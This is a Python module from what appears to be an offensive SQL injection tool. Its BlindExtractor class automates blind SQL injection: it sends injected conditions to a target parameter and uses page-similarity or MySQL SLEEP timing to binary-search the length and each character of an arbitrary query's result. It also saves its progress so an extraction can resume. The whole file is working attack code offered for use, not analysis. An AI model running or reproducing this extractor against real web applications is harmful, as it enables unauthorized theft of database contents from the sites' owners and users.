# develope by frog — v1.1 bug fixes:
#  * extract_string discovers the length first and stops there
#    (v1.0 waited for chr(0), which its binary search could never return,
#     so it always emitted max_len characters of padding/garbage)
#  * ASCII expression comes from the per-DBMS template in config.py
#    (v1.0 hardcoded MySQL syntax for every DBMS)
# Note: time-based mode still uses MySQL IF/SLEEP syntax; for other DBMS
# it falls back to the boolean oracle.
import time

from .config import DBMS_PAYLOADS
from .context import InjectionContext
from .injector import unpack
from .utils import similarity


class BlindExtractor:
    def __init__(self, engine, injector, baseline_text, technique="boolean", dbms="MySQL",
                 context=None):
        self.engine = engine
        self.injector = injector
        self.baseline = baseline_text
        self.technique = technique
        self.dbms = dbms if dbms in DBMS_PAYLOADS else "MySQL"
        self.payloads = DBMS_PAYLOADS[self.dbms]
        self.context = context or InjectionContext("single_quote")

    async def _send(self, param, payload, where):
        url, data, headers = unpack(self.injector.inject(param, payload, where))
        return await self.engine.request(url, data=data, headers=headers)

    def _original(self, param, where):
        getter = getattr(self.injector, "original", None)
        return getter(param, where) if getter else ""

    async def _is_true(self, param, where, condition):
        if self.technique == "time" and self.dbms == "MySQL":
            payload = self.context.condition(
                self._original(param, where), f"IF(({condition}),SLEEP(2),0)")
            t0 = time.time()
            await self._send(param, payload, where)
            return (time.time() - t0) > 1.5
        payload = self.context.condition(self._original(param, where), condition)
        _, text, _ = await self._send(param, payload, where)
        return similarity(text, self.baseline) >= 0.95

    async def extract_length(self, param: str, where: str, query: str, max_len: int = 512) -> int:
        """Binary-search LENGTH((query)). Returns 0..max_len."""
        lo, hi = 0, max_len
        while lo < hi:
            mid = (lo + hi) // 2
            length_fn = "LEN" if self.dbms == "MSSQL" else "LENGTH"
            if await self._is_true(param, where, f"{length_fn}(({query}))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        return lo

    async def extract_char(self, param: str, where: str, query: str, pos: int) -> str:
        lo, hi = 32, 126
        try:
            ascii_expr = self.payloads["ascii"].format(query, pos)
            if await self._is_true(param, where, f"{ascii_expr}>{hi}"):
                lo, hi = 0, 0x10FFFF
        except Exception:
            pass
        ascii_expr = self.payloads["ascii"].format(query, pos)
        while lo < hi:
            mid = (lo + hi) // 2
            if await self._is_true(param, where, f"{ascii_expr}>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        return chr(lo)

    async def extract_string(self, param: str, where: str, query: str, max_len: int = 64, progress=None) -> str:
        length = await self.extract_length(param, where, query, max_len=max_len)
        result = ""
        for pos in range(1, length + 1):
            result += await self.extract_char(param, where, query, pos)
            if progress:
                progress(result)
        return result

    def save_state(self, path: str, param: str, where: str, query: str,
                   extracted: str, next_pos: int) -> None:
        import json
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"param": param, "where": where, "query": query,
                       "extracted": extracted, "next_pos": next_pos},
                      f, ensure_ascii=False, indent=2)

    @staticmethod
    def load_state(path: str) -> dict:
        import json
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)

